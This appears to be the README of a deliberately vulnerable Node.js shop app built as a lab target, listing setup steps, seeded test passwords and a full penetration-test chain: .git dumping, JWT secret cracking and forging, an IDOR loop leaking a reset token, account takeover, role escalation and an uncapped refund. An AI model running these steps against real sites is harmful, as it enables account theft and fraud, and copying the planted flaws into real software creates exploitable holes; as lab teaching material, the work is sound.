# Shop App

A small e-commerce web application built with Node.js, Express, PostgreSQL (Neon-hosted), and plain HTML/CSS/JS.

## Setup

1. Install dependencies:
   ```bash
   npm install
   ```

2. Create a `.env` file from `.env.example` and fill in your Neon PostgreSQL connection string and two separate JWT secrets:
   ```env
   DATABASE_URL=postgres://user:pass@<neon-host>/shopdb?sslmode=require
   USER_JWT_SECRET=<random-secret-for-customers>
   STAFF_JWT_SECRET=<different-random-secret-for-staff>
   PORT=3000
   ```

3. Apply the schema and seed sample data:
   ```bash
   npm run seed
   ```

4. Start the server:
   ```bash
   npm start
   ```

   Open `http://localhost:3000` in your browser.

## Seeded Accounts

| Role | Email | Password |
| --- | --- | --- |
| Demo customer | `demo@shop.local` | `password123` |
| Support staff | `support@shop.local` | `SupportPassword123!` |
| Admin staff | `admin@shop.local` | `AdminPassword123!` |
| Regular users | `alice@example.com`, `bob@example.com`, `charlie@example.com`, `dana@example.com` | `UserPass123!` |

## Pages

- Storefront: `/index.html`
- Product detail: `/product.html?id=<id>`
- Cart & checkout: `/cart.html`
- Customer orders & lookup by ID: `/orders.html`
- Customer login / register / password reset: `/login.html`, `/register.html`, `/reset-password.html`
- Staff login (direct URL only — not linked from main navigation): `/staff-login.html`
- Support dashboard: `/support.html`
- Admin dashboard: `/admin.html`

## ImageMagick Thumbnail Generation

`POST /admin/products/upload-image` calls ImageMagick's `convert` CLI to generate a `300x300` thumbnail. On Windows with ImageMagick 7, you can set `IMAGEMAGICK_BIN=magick` in `.env` if the legacy `convert` command is not on your `PATH`.


## Penetration Test — Attack Chain

Target: `192.168.100.10:3000` (Kali attacker VM, host-only network)

```bash
# ===== 0. Connectivity =====
ping -c 2 192.168.100.10
curl http://192.168.100.10:3000/

# ===== 1. Recon =====
curl http://192.168.100.10:3000/robots.txt
curl http://192.168.100.10:3000/.git/HEAD
git-dumper http://192.168.100.10:3000/.git/ ./dumped-src

# ===== 2. JWT Foothold =====
curl http://192.168.100.10:3000/register -X POST -H "Content-Type: application/json" \
  -d '{"email":"me@test.com","password":"testpass1"}'

curl http://192.168.100.10:3000/login -X POST -H "Content-Type: application/json" \
  -d '{"email":"me@test.com","password":"testpass1"}'
# -> copy the returned token as TOKEN

# crack signing secret offline
python3 jwt_tool.py <TOKEN> -C -d /usr/share/wordlists/rockyou.txt
# -> confirms secret: shop123

# forge token with verified:true
python3 jwt_tool.py <TOKEN> -S hs256 -p "shop123" -I -pc verified -pv true
# -> copy forged token as FORGED_TOKEN

# ===== 3. IDOR — find leaked reset token =====
for i in $(seq 1 10); do
  echo "order $i:"
  curl -s -H "Authorization: Bearer <FORGED_TOKEN>" http://192.168.100.10:3000/order/$i
  echo
done
# -> order 2 leaks: reset_token=a1b2c3d4e5f6, owner support@shop.local

# ===== 4. Account Takeover =====
curl http://192.168.100.10:3000/reset-password -X POST -H "Content-Type: application/json" \
  -d '{"token":"a1b2c3d4e5f6","newPassword":"newpass123"}'

curl http://192.168.100.10:3000/staff-login -X POST -H "Content-Type: application/json" \
  -d '{"email":"support@shop.local","password":"newpass123"}'
# -> copy returned token as SUPPORT_TOKEN

# ===== 5. Privilege Escalation =====
curl http://192.168.100.10:3000/support/update-profile -X POST \
  -H "Authorization: Bearer <SUPPORT_TOKEN>" -H "Content-Type: application/json" \
  -d '{"role":"admin"}'

curl http://192.168.100.10:3000/staff-login -X POST -H "Content-Type: application/json" \
  -d '{"email":"support@shop.local","password":"newpass123"}'
# -> copy returned token as ADMIN_TOKEN (role now admin)

# ===== 6. Refund Abuse (Financial Fraud) =====
curl http://192.168.100.10:3000/admin/refund -X POST \
  -H "Authorization: Bearer <ADMIN_TOKEN>" -H "Content-Type: application/json" \
  -d '{"amount":9999,"accountId":2}'
# -> confirms refund issued with no re-auth, no cap, no log
```

